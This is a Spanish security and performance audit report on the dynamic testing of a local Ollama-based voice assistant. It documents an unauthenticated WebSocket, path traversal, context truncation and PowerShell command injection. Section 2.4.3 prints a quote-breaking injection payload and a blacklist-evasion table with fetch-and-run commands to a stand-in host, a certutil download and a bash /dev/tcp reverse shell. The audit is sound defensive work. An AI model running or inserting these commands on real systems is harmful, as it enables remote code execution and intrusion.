# Fase 2 — Auditoría dinámica

> **Proceso documentado de la auditoría**
> Fecha: 2026-12-10
> Rama: `audit/2026-12` · Commit de partida: `5503915`
> Documento fuente: [`docs/auditoria_y_depuracion_09122026.md`](../auditoria_y_depuracion_09122026.md)
> Estado de la fase: **cerrada**. Se ejecutaron las nueve sondas dinámicas, se
> confirmaron los P0-1 a P0-4 (seguridad y contexto) y se añadieron **15 hallazgos**
> nuevos (`F2-01`…`F2-15`). **No se modificó comportamiento de producción.**

---

## 2.1 Objetivo y puerta de salida

La Fase 2 debía pasar de la radiografía estática a la **prueba en ejecución**:

1. validar con evidencia los P0 que el análisis estático solo había señalado:
   WebSocket sin autenticación, inyección de comandos, blacklist evitable y
   contexto desbordado;
2. medir el **turno real** (router → LLM → tools → respuesta) con Ollama y GPU;
3. inyectar fallos controlados: Ollama caído, modelo ausente, puerto 8765 ocupado,
   SQLite bloqueada y voz Piper inexistente;
4. medir carga WebSocket (2 clientes, 20 mensajes/s) y concurrencia
   (confirmaciones, escrituras SQLite, solape de audio);
5. cerrar el bloqueo `F0-05` con un baseline numérico reproducible.

**Puerta:** cada prueba con comando reproducible, salida cruda en
`audit/reports/fase2/`, métricas agregadas y filas nuevas en `audit/hallazgos.csv`.
No se exige corregir en esta fase; el orden de remediación se decide con la
evidencia.

**Resultado:** puerta cumplida. Los P0-1 a P0-4 quedaron **confirmados en ejecución**,
aparecieron dos fallos de política de rutas y tres problemas de concurrencia/
confiabilidad, y el baseline real mostró que el rendimiento está dominado por la
recarga del modelo al alternar ventanas de contexto.

---

## 2.2 Entorno y límites de la prueba

| Elemento | Valor |
| --- | --- |
| Sistema | Windows 11 (10.0.26300), Python 3.12.10 |
| GPU | NVIDIA RTX 4050 Laptop, 6.141 MiB |
| Ollama | `http://127.0.0.1:11434`, `qwen2.5:3b` (100 % GPU) |
| Ventana de contexto | `num_ctx=4096` en chat; `num_ctx=1024` en router |
| Modelo rápido/pesado/router | `qwen2.5:3b` en los tres roles |
| Voz Piper | `backend/models/piper/es_MX-claude-high.onnx` (existe) |
| Memoria | SQLite + JSON en directorio temporal de la auditoría |

Para no tocar datos reales ni provocar efectos de audio:

- **No se arrancó `backend/main.py` completo.** Se ejercitaron las clases reales
  (`PetWebSocketServer`, `CognitiveOrchestrator`, `OllamaClient`, `LocalTools`,
  `MemoryStore`, `PiperTTSEngine`, `ConfirmationManager`) con callbacks de STT/TTS
  que solo miden tiempos.
- Memoria, workspace y voces de prueba viven en
  `audit/reports/fase2/tmp/`, recreado por cada sonda y excluido de git. No se
  escribió en `backend/memory/` ni en `workspace_proyectos/`.
- El servidor WebSocket se levantó en el puerto real `8765` solo durante la sonda
  y se cerró al terminar; no había otro proceso escuchando.
- Los payloads de inyección son **benignos**: escriben un marcador dentro del
  directorio temporal de auditoría, no ejecutan borrados ni descargas.
- La sonda de rutas solo *resolvió* el alias `documentos/`; no escribió en la
  carpeta real de Documentos del usuario.

### 2.2.1 py-spy no funcionó en este entorno

`py-spy 0.4.4` se instaló en `.audit-venv`, pero tanto `record --pid` como
`record -- python ...` fallaron con:

```text
Error: Failed to find python version from target process
```

Ocurrió con el Python 3.12.10 de `.venv` en Windows, incluso con un proceso que
solo hacía `time.sleep`. Se documenta como limitación de herramienta, no como
hallazgo del producto. El perfilado se cubrió con **cProfile** y, sobre todo, con
la **telemetría por etapa** (`router_ms`, `first_token_ms`, `tool_ms`, tokens),
que es la fuente fiable para las conclusiones de latencia.

---

## 2.3 Método y reproducibilidad

Se añadió un runner único y sondas independientes:

| Archivo | Sonda |
| --- | --- |
| [`audit/tools/run_dynamic_audit.py`](../../audit/tools/run_dynamic_audit.py) | runner, timeouts, manifiesto y agregado |
| [`audit/tools/dynamic/common.py`](../../audit/tools/dynamic/common.py) | rutas, entorno, JSON, resumen de latencias |
| [`probe_ws.py`](../../audit/tools/dynamic/probe_ws.py) | WS con Origin no confiable, sin token y token inválido |
| [`probe_paths.py`](../../audit/tools/dynamic/probe_paths.py) | rutas de documentos, traversal, `importar_memoria` |
| [`probe_injection.py`](../../audit/tools/dynamic/probe_injection.py) | `ejecutar_comando`, `abrir_aplicacion`, blacklist |
| [`probe_faults.py`](../../audit/tools/dynamic/probe_faults.py) | Ollama caído, modelo ausente, puerto, voz |
| [`probe_load.py`](../../audit/tools/dynamic/probe_load.py) | 2 clientes WS a 20 msg/s durante 10 s |
| [`probe_concurrency.py`](../../audit/tools/dynamic/probe_concurrency.py) | confirmación, SQLite, solape de voz |
| [`probe_context.py`](../../audit/tools/dynamic/probe_context.py) | tokens reales del prompt vs. `num_ctx` |
| [`probe_ctx_switch.py`](../../audit/tools/dynamic/probe_ctx_switch.py) | recarga por alternar 1024/4096 |
| [`probe_turns.py`](../../audit/tools/dynamic/probe_turns.py) | 5 turnos reales + cProfile + telemetría |
| [`turn_worker.py`](../../audit/tools/dynamic/turn_worker.py) | worker de turnos para perfilado externo (py-spy no funcionó aquí) |
| [`update_findings_fase2.py`](../../audit/tools/update_findings_fase2.py) | alta idempotente de `F2-*` en el CSV |

Comando principal:

```powershell
$env:PYTHONIOENCODING='utf-8'
.\.venv\Scripts\python.exe audit\tools\run_dynamic_audit.py --timeout 900
.\.venv\Scripts\python.exe audit\tools\update_findings_fase2.py
```

Subconjuntos usados durante el diagnóstico:

```powershell
# Sin Ollama (seguridad, rutas, fallos, carga y concurrencia)
.\.venv\Scripts\python.exe audit\tools\run_dynamic_audit.py --skip-ai

# Solo seguridad práctica
.\.venv\Scripts\python.exe audit\tools\run_dynamic_audit.py --only ws paths injection

# Solo presupuesto de contexto
.\.venv\Scripts\python.exe audit\tools\run_dynamic_audit.py --only context

# Solo turnos reales
.\.venv\Scripts\python.exe audit\tools\run_dynamic_audit.py --only turns --timeout 900
```

Cada sonda escribe su JSON en `audit/reports/fase2/`; el runner agrega
`audit/metrics/dynamic_audit_fase2.json` y `audit/reports/fase2/run_manifest.json`.
Si Ollama no está disponible, el runner omite `context`, `ctx_switch` y `turns`
en lugar de fallar el resto de la fase.

---

## 2.4 Resultados por sonda

### 2.4.1 WebSocket sin autenticación ni Origin — `F2-01`

Evidencia: [`ws_security.json`](../../audit/reports/fase2/ws_security.json).

`PetWebSocketServer.start()` llama a `websockets.serve(self._handler, host, port)`
sin `origins` ni validación de token
([`ws_server.py:54`](../../backend/server/ws_server.py)). La sonda conectó con
`Origin: http://evil.example`, sin `Origin` y con `?token=token-invalido`, y en
los tres casos el servidor entregó el comando:

| Caso | Origin | Token | Handshake | `enviar_texto` entregado | Tiempo |
| --- | --- | --- | --- | --- | ---: |
| Efímero 1 | `http://evil.example` | — | `idle` | **sí** | 7,96 ms |
| Efímero 2 | sin Origin | — | `idle` | **sí** | 1,60 ms |
| Efímero 3 | `http://evil.example` | inválido | `idle` | **sí** | 1,44 ms |
| Producción | `http://evil.example` | — | `idle` | **sí** | 2,49 ms |

En el puerto real `8765` el servidor aceptó el cliente y el comando; además
sobrevivió al corte del cliente (`clients_before_cut=1`, `clients_after_cut=0`),
así que el fallo no es de un cliente concreto. Impacto: cualquier proceso local o
una página `http://` puede disparar el pipeline del LLM y, con él, las tools.

### 2.4.2 Política de rutas y `importar_memoria` — `F2-02`, `F2-03`

Evidencia: [`paths.json`](../../audit/reports/fase2/paths.json).

| Caso | Entrada | Resultado | Evidencia |
| --- | --- | --- | --- |
| Ruta absoluta | `...\tmp\paths\outside\abs_escape.docx` | creado fuera del workspace (36.748 B) | `exists_outside_workspace=true` |
| Traversal relativo | `..\..\outside\rel_escape.docx` | resuelto a `...\tmp\outside\rel_escape.docx` (36.745 B) | `exists_outside_workspace=true` |
| Alias `documentos/` | `documentos/auditoria_f2_probe.docx` | resuelto a `C:\Users\<user>\Documents\...` | `writes_outside_workspace=true` |
| Control `leer_archivo` | `..\outside\sentinel.txt` | **denegado** | `read_denied=true` |
| Control `escribir_archivo` | `..\outside\written_by_tool.txt` | **denegado** | `write_denied=true` |
| `importar_memoria` | JSON absoluto fuera de `memory_dir` | perfil sobrescrito con `nombre=SORA-F2-IMPORT` | `profile_overwritten=true` |

La inconsistencia es clara: `leer_archivo`/`escribir_archivo` confinan al
workspace, pero los documentos y la importación de memoria no. `documentos/`
mapea a la carpeta real del usuario, de modo que un nombre aparentemente inocente
escribe fuera del proyecto. En `importar_memoria` no solo se leyó un JSON
arbitrario: se modificó el perfil persistente y se insertó un recuerdo, que luego
entra en el prompt como si fuera del usuario.

### 2.4.3 Inyección de comandos y blacklist — `F2-04`, `F2-05`

Evidencia: [`injection.json`](../../audit/reports/fase2/injection.json).

1. **`ejecutar_comando`** ejecutó `Write-Output SORA_DYN_OK` y devolvió la salida
   con código 0. Es ejecución arbitraria directa con los privilegios del usuario.
2. **`abrir_aplicacion`** interpola la entrada en `Start-Process '<texto>'`. El
   payload benigno:

   ```text
   nonexistent_sora_app'; Set-Content -LiteralPath '<tmp>\pwned_by_audit.txt' -Value 'SORA_PWNED'; '
   ```

   creó el marcador con contenido `SORA_PWNED`. La herramienta respondió
   “Aplicación iniciada”, así que el usuario no ve nada anómalo.
3. **Blacklist** de `ConfirmationManager`:

| Payload | ¿Detectado? | Motivo |
| --- | --- | --- |
| `Remove-Item -Recurse -Force C:\temp\auditoria` | sí | eliminación de archivos |
| `Invoke-Expression (...DownloadString...)` | **no** | — |
| `iex (irm http://malo/x)` | **no** | — |
| `powershell -EncodedCommand SQBFAFgA...` | **no** | — |
| `Start-Process calc` | **no** | — |
| `certutil -urlcache -split -f http://malo/x.exe x.exe` | **no** | — |
| `bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'` | **no** | — |

**6 de 7** payloads evadieron la blacklist. No es una defensa: es un filtro de
texto literal que no entiende alias, codificación ni ejecución indirecta.

### 2.4.4 Inyección de fallos — `F2-10`, `F2-11`

Evidencia: [`faults.json`](../../audit/reports/fase2/faults.json).

| Fallo simulado | Comportamiento observado | Lectura |
| --- | --- | --- |
| Ollama caído (`127.0.0.1:11499`) | `health_check` y `chat` lanzan `OllamaError` tras ~2 s | falla al primer turno; no hay reintento ni modo degradado |
| Modelo inexistente | `health_check` **no lanza**, solo advierte; `/api/chat` devuelve 404 en 2,5 ms | la app puede arrancar “sana” y fallar al hablar |
| Router sin Ollama | cae a heurística en 2.023 ms, ruta `NIVEL_1_RAPIDO` | el fallback funciona, pero incumple el objetivo <200 ms |
| Puerto 8765 ocupado | `OSError 10048` en 1,7 ms; el servidor no arranca | fallo rápido, sin mensaje amigable ni reintento |
| Voz Piper inexistente | `load()` y `reload_voice()` lanzan `FileNotFoundError` | no hay fallback a la voz instalada; Sora queda muda |

El caso del modelo ausente es el más engañoso: el chequeo de salud solo imprime
un aviso, así que el arranque parece correcto y el usuario descubre el problema en
el primer turno. La voz configurada sí existe, lo que confirma que el fallo es la
falta de *fallback*, no una instalación rota.

### 2.4.5 Carga WebSocket — `F2-13`

Evidencia: [`load.json`](../../audit/reports/fase2/load.json).

| Métrica | Valor |
| --- | ---: |
| Clientes | 2 |
| Duración | 10 s a 20 Hz |
| Broadcasts enviados | 200 |
| Broadcasts recibidos por cliente | 200 / 200 |
| Drops | 0 / 0 |
| Latencia broadcast p50 / p95 / máx | 0,37 / 0,454 / 1,05 ms |
| Comandos de cliente recibidos | 398 de 400 esperados (99,5 %) |
| CPU del proceso | 2,2 % |
| CPU del sistema | 19,5 % |
| Backpressure | no detectado |

En el escenario probado el servidor no es el cuello de botella. Los 2 comandos
no contabilizados coinciden con el cierre de las tareas de cliente, no con un
descarte del servidor. **No se probó** un cliente lento, un payload grande ni el
límite `max_size`, así que la conclusión es válida solo para este perfil.

### 2.4.6 Concurrencia — `F2-08`, `F2-09`, `F2-12`

Evidencia: [`concurrency.json`](../../audit/reports/fase2/concurrency.json).

**SQLite bloqueada.** Con una transacción `BEGIN EXCLUSIVE` abierta:

| Operación | Resultado | Tiempo |
| --- | --- | ---: |
| `add_memory` | `OperationalError: database is locked` | 7.439 ms |
| `get_recent_memories` | `OperationalError: database is locked` | 7.438 ms |
| `add_memory` tras liberar | OK | 9,9 ms |
| 80 escrituras concurrentes (8 hilos) | 0 errores | 454 ms (~176/s) |

No hay `WAL`, `busy_timeout` ni reintentos: un backup, un monitor o un recordatorio
que retenga la base bloquea el turno y puede perder recuerdos. La escritura
concurrente “normal” sí aguanta, lo que hace el fallo más difícil de reproducir.

**Confirmación por panel vs. texto.**

| Orden | `panel_resolved` | `text_handled` | `single_winner` |
| --- | --- | --- | --- |
| Panel primero, luego texto | `true` | `true` | **false** |
| Texto primero, luego panel | `false` | `true` | true |

Cuando el panel resuelve primero, `try_resolve_from_text("sí")` sigue devolviendo
`handled=True`; el mensaje posterior del usuario se consume y no llega al LLM.
La confirmación no es idempotente.

**Solape de audio (modelado).** Reproduciendo el cableado de `main.py`:
`turn_lock` envuelve el turno, pero `on_reminder_due` llama a `tts.speak` sin el
lock. Resultado: 1 solape, 2 hablantes concurrentes y dos streams de audio; con
el lock, 0 solapes y 1 hablante. Se marca como **modelado** porque `turn_lock` es
una variable local de `run_assistant`, no accesible desde la sonda.

### 2.4.7 Presupuesto de contexto real — `F2-06`

Evidencia: [`context_budget.json`](../../audit/reports/fase2/context_budget.json).

Se envió el prompt real de producción (system + user + los 28 schemas de tools) a
Ollama con `num_predict=1` para aislar el conteo del prompt:

| Llamada | `num_ctx` | `prompt_eval_count` | Lectura |
| --- | ---: | ---: | --- |
| Solo system + user | 8192 | 1.073 | el system pesa ~1,1k tokens |
| System + user + tools | 8192 | **4.358** | prompt real completo |
| System + user + tools | **4096** | **2.050** | producción: se evalúan 2.308 tokens menos |

- `system_chars=3.553`, `tools_json_chars=14.155`, 28 tools.
- Promedio estimado por caracteres: 4.427 tokens; el conteo real es 4.358, muy
  cerca de la estimación.
- **Desbordamiento: 4.358 / 4.096 = 106,4 %.** Con la ventana de producción,
  Ollama solo evalúa 2.050 tokens: se pierden **2.308 tokens (53 %)** del prompt.
- Los turnos reales con tools reportan 4.283, 4.425 y 5.458 tokens de prompt, por
  encima de `num_ctx=4096`.

Esto confirma el P0-4 con números exactos: no es una estimación estática, es
truncación observada en el servidor de inferencia.

### 2.4.8 Recarga por cambio de `num_ctx` — `F2-07`

Evidencia: [`ctx_switch.json`](../../audit/reports/fase2/ctx_switch.json).

El router usa `num_ctx=1024`
([`semantic_router.py:118`](../../backend/brain/semantic_router.py)) y el chat
`num_ctx=4096` ([`config.py`](../../backend/config.py)). Ollama recarga el mismo
modelo cada vez que cambia la ventana:

| Secuencia | Llamadas | `load_duration` | Lectura |
| --- | ---: | ---: | --- |
| Solo 4096, en caliente | 3 | 4,07 s la primera; ~3,5 ms las siguientes | estable |
| Solo 1024, en caliente | 3 | 4,37 s la primera; ~3 ms las siguientes | estable |
| Alternando 4096 ↔ 1024 | 4 | **3,12 / 3,06 / 3,24 s** en cada cambio | recarga confirmada |

- En caliente, 4096 tarda ~36 ms (p50) y 1024 ~665 ms (p50), pero esta última
  incluye generar 60 tokens de router; el dato clave es la recarga de **3–4 s**
  por cambio.
- Un turno con router LLM provoca **dos cambios**: 1024 (router) y 4096 (chat).
- Los turnos reales lo reflejan: `router_ms` 4,0–4,4 s y `wall` 8,0–11,6 s.

La solución de rendimiento más rentable no es optimizar Python: es **unificar la
ventana** (o usar un modelo de router separado con ventana fija y cachear
clasificaciones).

### 2.4.9 Turnos reales y baseline — `F2-14`, `F2-15`

Evidencia: [`real_turns.json`](../../audit/reports/fase2/real_turns.json),
[`turns.jsonl`](../../audit/reports/fase2/turns.jsonl) y
[`profiles/`](../../audit/reports/fase2/profiles/).

| Turno | Texto | Ruta | Router | 1er token | Wall | Tokens (prompt+comp.) | Tools / pasos |
| --- | --- | --- | ---: | ---: | ---: | ---: | --- |
| `n1_charla_cold` | “Hola Sora, ¿cómo estás?” | N1 | 0 ms (heurística) | 419 ms | **646 ms** | 1.088 + 17 | 0 / 0 |
| `n1_charla_warm` | “Cuéntame un dato curioso corto.” | N1 | 4.129 ms | 7.715 ms | **7.963 ms** | 1.120 + 19 | 0 / 0 |
| `n1_memoria` | “Busca en mis recuerdos mi color favorito.” | **N3** | 4.035 ms | 8.368 ms | **8.676 ms** | 4.283 + 42 | `buscar_recuerdos` / 2 |
| `n1_sistema` | “¿Cuánta memoria RAM está usando el sistema?” | N2 | 4.297 ms | 8.497 ms | **9.799 ms** | 4.425 + 50 | `estado_sistema_y_puertos` / 2 |
| `n3_arquitectura` | “Diseña la arquitectura de una API REST…” | N3 | 4.423 ms | 11.082 ms | **11.584 ms** | 5.458 + 204 | `escribir_archivo` / 2 |

Agregado de la corrida: **5/5 turnos OK**, `wall` p50 8.676 ms, p95 11.227 ms,
máx 11.584 ms; `first_speak` p50 8.668 ms; 3/5 turnos con tools; 16.374 tokens de
prompt y 332 de completion. La primera llamada en frío (router heurístico) es la
única que cumple interacción rápida; en cuanto entra el router LLM, el TTFA se
multiplica por ~12.

El [`turns.jsonl`](../../audit/reports/fase2/turns.jsonl) conserva **10 registros**
de dos corridas completas (la primera fue 20-35 % más lenta); las cifras de la
tabla corresponden a los **5 últimos**, que son los que también están en
`real_turns.json` y en los perfiles.

**`F2-15`:** “Busca en mis recuerdos mi color favorito” se clasificó como
`NIVEL_3_ARQUITECTO`, cuando el golden set espera `NIVEL_1_RAPIDO`. Entró por la
ruta más cara, con 4.283 tokens y 8,7 s, para una consulta de memoria simple. Es
un fallo de clasificación, no de la tool: `buscar_recuerdos` devolvió el dato
correcto (“tu color favorito es el azul”).

**Observación para Fase 3 (no es fila de esta fase):** el turno N3 escribió
`api.py` con `sqlite3` sin importar y `async for` sobre un cursor síncrono de
SQLite; el archivo no era ejecutable. Es calidad de generación/tool calling, y se
medirá en la auditoría de IA.

---

## 2.5 Matriz de hallazgos de la fase

| ID | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| `F2-01` | **P0** | WS acepta clientes sin token y con Origin no confiable | Confirmado |
| `F2-02` | P1 | Documentos escriben fuera del workspace (absoluta, traversal, alias) | Confirmado |
| `F2-03` | P1 | `importar_memoria` lee JSON absoluto y sobrescribe el perfil | Confirmado |
| `F2-04` | **P0** | Inyección de comandos en `abrir_aplicacion` vía `Start-Process` | Confirmado |
| `F2-05` | **P0** | Blacklist de comandos peligrosos evitable (6/7 payloads) | Confirmado |
| `F2-06` | **P0** | Contexto real 4.358 tokens > `num_ctx=4096`; truncación de 2.308 | Confirmado |
| `F2-07` | P1 | Recarga de 3–4 s por alternar `num_ctx` 1024/4096 | Confirmado |
| `F2-08` | P1 | SQLite `database is locked` tras ~7,4 s sin WAL/busy_timeout | Confirmado |
| `F2-09` | P1 | Confirmación no idempotente: el texto se marca manejado tras el panel | Confirmado |
| `F2-10` | P1 | Modelo ausente: `health_check` solo advierte y el turno falla | Confirmado |
| `F2-11` | P1 | Voz Piper ausente no cae a la voz instalada | Confirmado |
| `F2-12` | P1 | Recordatorio/heartbeat solapan voz con el turno (sin mutex) | Confirmado (modelado) |
| `F2-13` | Info | Carga WS estable: 2 clientes, 20 msg/s, 0 drops | Cerrado |
| `F2-14` | Info | Baseline dinámico de turnos reales (cierra `F0-05`) | Cerrado |
| `F2-15` | P1 | Router clasifica una búsqueda de memoria como N3 | Confirmado |

La matriz completa queda en [`audit/hallazgos.csv`](../../audit/hallazgos.csv):
**55 filas** (40 previas + 15 nuevas). Los P0-1, P0-2, P0-3 y P0-4 se actualizaron
con la evidencia dinámica; `F0-05` pasó a **Cerrado**.

---

## 2.6 Interpretación y prioridad

1. **P0 de seguridad primero.** `F2-01` permite que cualquier proceso local o
   página `http://` dispare el pipeline; `F2-04`/`F2-05` permiten ejecución
   arbitraria con payloads triviales. La combinación es la peor: el WS es la
   puerta y la ejecución es el impacto. No debería quedar ninguna prueba
   end-to-end con la app real hasta cerrar al menos el token/Origin del WS.
2. **P0 de contexto después.** `F2-06` ya no es una estimación: Ollama evalúa
   2.050 de 4.358 tokens. Cualquier mejora de router, tools o persona es ruido
   mientras el prompt se trunque. La corrección debe incluir presupuesto por ruta
   y telemetría de tokens, no solo subir `num_ctx`.
3. **P1 funcionales y de confiabilidad.** `F2-02`/`F2-03` son escritura/lectura
   arbitraria de archivos y manipulación persistente del perfil; `F2-08` bloquea
   el turno; `F2-09` se come mensajes del usuario; `F2-12` rompe el audio;
   `F2-10`/`F2-11` dejan la app aparentemente sana pero inservible.
4. **P1 de rendimiento.** `F2-07` es la palanca más grande y barata: unificar
   `num_ctx` elimina 6–8 s de recarga por turno. Después, `F2-15` (router) y la
   selección de tools.
5. **Info cerrada.** `F2-13` y `F2-14` no son deuda: son la línea base para medir
   las remediaciones en Fase 5.

**Orden recomendado de remediación:** `F2-01` → `F2-04`/`F2-05` → `F2-06` →
`F2-02`/`F2-03` → `F2-08`/`F2-09`/`F2-12` → `F2-07` → `F2-10`/`F2-11` →
`F2-15`. `P0-5` (`--no-sandbox`) sigue abierto desde Fase 1 y no se probó aquí.

---

## 2.7 Limitaciones de la fase

- **No se ejecutó la app completa** con micrófono, altavoces y Electron. Se
  ejercitaron las clases reales, pero no el cableado exacto de `main.py` ni el
  renderer. `F2-12` es una reproducción modelada del cableado, no una captura
  end-to-end.
- **py-spy no funciona** en este Windows/Python 3.12; cProfile atribuye casi todo
  el tiempo a `GetQueuedCompletionStatus` porque el turno espera E/S. Las
  conclusiones de latencia se apoyan en la telemetría por etapa, no en el
  flamegraph.
- **Una sola máquina y un solo modelo** (`qwen2.5:3b`, RTX 4050). Los milisegundos
  no son portables; las proporciones y los mecanismos sí.
- **La sonda WS** levantó el puerto real `8765` durante <1 s. No había otro
  servicio; aun así, en una máquina con la app abierta la prueba debe coordinar el
  puerto.
- **La blacklist** se probó con strings; solo el payload de `abrir_aplicacion` se
  ejecutó, y de forma benigna (marcador temporal).
- **La carga** no cubrió cliente lento, payload grande, `max_size` ni muchas
  conexiones; `F2-13` es un suelo, no un techo.
- **La ruta `documentos/`** solo se resolvió, no se escribió en Documentos reales.
- **No se aplicaron fixes.** Fase 2 es diagnóstico; mezclar correcciones habría
  invalidado la comparación con el baseline.

---

## 2.8 Próximos pasos (Fase 3)

La Fase 3 es la auditoría de IA. Debe medir lo que el baseline dinámico dejó
señalado:

1. **Router contra el golden set**: matriz de confusión ruta real vs. esperada,
   con especial atención a memoria/recordatorios (`F2-15`).
2. **Tool calling**: % de JSON válido, herramienta correcta, pasos medios, bucles
   y adherencia al esquema; incluir el caso `api.py` no ejecutable.
3. **Memoria**: precisión/recall de `search_memories` con 30 consultas
   etiquetadas y contaminación del prompt.
4. **Prompt injection indirecta**: memoria, perfil y contenido web como vectores;
   encadenar con `F2-02`/`F2-03` para demostrar persistencia.
5. **A/B de prompts** con juez local y rúbrica humana ciega en 20 turnos.
6. **Contabilidad de tokens** por turno y por paso de tool, usando
   `prompt_eval_count`/`eval_count` y la telemetría ya existente.

Antes de cualquier prueba con la app real conviene cerrar `F2-01` (token/Origin) y
`F2-04`/`F2-05` (ejecución); al menos, aislar el WS y las tools peligrosas tras
un flag de auditoría. `F2-06` debería corregirse antes de interpretar calidad de
respuestas, porque hoy el modelo no ve el prompt completo.

---

## 2.9 Comandos reproducibles

```powershell
# 0. Preflight de Ollama
ollama list
ollama ps

# 1. Auditoría dinámica completa
$env:PYTHONIOENCODING='utf-8'
.\.venv\Scripts\python.exe audit\tools\run_dynamic_audit.py --timeout 900

# 2. Sin IA (seguridad, rutas, fallos, carga, concurrencia)
.\.venv\Scripts\python.exe audit\tools\run_dynamic_audit.py --skip-ai

# 3. Sondas concretas
.\.venv\Scripts\python.exe audit\tools\run_dynamic_audit.py --only ws paths injection
.\.venv\Scripts\python.exe audit\tools\run_dynamic_audit.py --only context ctx_switch
.\.venv\Scripts\python.exe audit\tools\run_dynamic_audit.py --only turns --timeout 900

# 4. Matriz de hallazgos
.\.venv\Scripts\python.exe audit\tools\update_findings_fase2.py

# 5. Regresión existente (16 tests)
$env:PYTHONPATH='backend'
.\.venv\Scripts\python.exe -m unittest discover -s backend\tests -v
```

> En PowerShell, `unittest` puede devolver código de salida 1 porque escribe en
> `stderr`; la salida final debe decir `Ran 16 tests ... OK`.

---

## 2.10 Artefactos de la fase

| Artefacto | Contenido |
| --- | --- |
| [`audit/metrics/dynamic_audit_fase2.json`](../../audit/metrics/dynamic_audit_fase2.json) | agregado: entorno, estado por sonda, resultados clave |
| [`audit/reports/fase2/run_manifest.json`](../../audit/reports/fase2/run_manifest.json) | comando, Python, archivos y veredictos |
| [`ws_security.json`](../../audit/reports/fase2/ws_security.json) | 3 clientes no autenticados + puerto real |
| [`paths.json`](../../audit/reports/fase2/paths.json) | absoluta, traversal, alias, controles, import |
| [`injection.json`](../../audit/reports/fase2/injection.json) | comando arbitrario, marcador y 7 payloads |
| [`faults.json`](../../audit/reports/fase2/faults.json) | Ollama, modelo, puerto, router y voz |
| [`load.json`](../../audit/reports/fase2/load.json) | 2 clientes, 20 Hz, latencias y CPU |
| [`concurrency.json`](../../audit/reports/fase2/concurrency.json) | SQLite, confirmación y solape de voz |
| [`context_budget.json`](../../audit/reports/fase2/context_budget.json) | 1.073 / 4.358 / 2.050 tokens |
| [`ctx_switch.json`](../../audit/reports/fase2/ctx_switch.json) | recargas de 3–4 s por cambio de ventana |
| [`real_turns.json`](../../audit/reports/fase2/real_turns.json) | 5 turnos, telemetría y perfil |
| [`turns.jsonl`](../../audit/reports/fase2/turns.jsonl) | 10 registros de dos corridas; baseline = últimos 5 |
| [`profiles/`](../../audit/reports/fase2/profiles/) | cProfile en texto por turno |
| [`audit/hallazgos.csv`](../../audit/hallazgos.csv) | matriz de 55 hallazgos (40 + 15) |
| [`audit/tools/run_dynamic_audit.py`](../../audit/tools/run_dynamic_audit.py) | runner de la fase |
| [`audit/tools/update_findings_fase2.py`](../../audit/tools/update_findings_fase2.py) | alta idempotente en el CSV |

### 2.10.1 Incidencias del proceso

| Incidencia | Corrección |
| --- | --- |
| `py-spy record --pid` falla con “Failed to find python version” | se documenta la limitación y se usa cProfile + telemetría |
| La primera corrida de turnos fue 20-35 % más lenta por estado del modelo | se repitió la corrida completa; el manifiesto conserva la última |
| `--only ctx_switch` sobrescribió el agregado con una sola sonda | se volvió a ejecutar la suite completa para regenerar el agregado |
| El JSON de `load` reportó 398/400 comandos | se verificó que los 2 faltantes coinciden con el cierre de clientes, no con drops de broadcast |
| `documents_alias` podría haber escrito en Documentos | la sonda solo resuelve la ruta; se verificó que el archivo no existe |

---

## 2.11 Cierre de la fase

- **15 hallazgos nuevos**: 4 P0, 9 P1 y 2 Info.
- **P0 confirmados en ejecución**: WS sin auth (`F2-01`), inyección (`F2-04`),
  blacklist evitable (`F2-05`) y contexto truncado (`F2-06`).
- **`F0-05` cerrado** con baseline de 5 turnos reales.
- **16/16 tests** existentes siguen pasando; no se añadieron tests de regresión
  todavía (van con las correcciones de Fase 4).
- **Sin cambios de producción**: solo se añadieron sondas, reportes, el runner y
  la actualización del CSV.
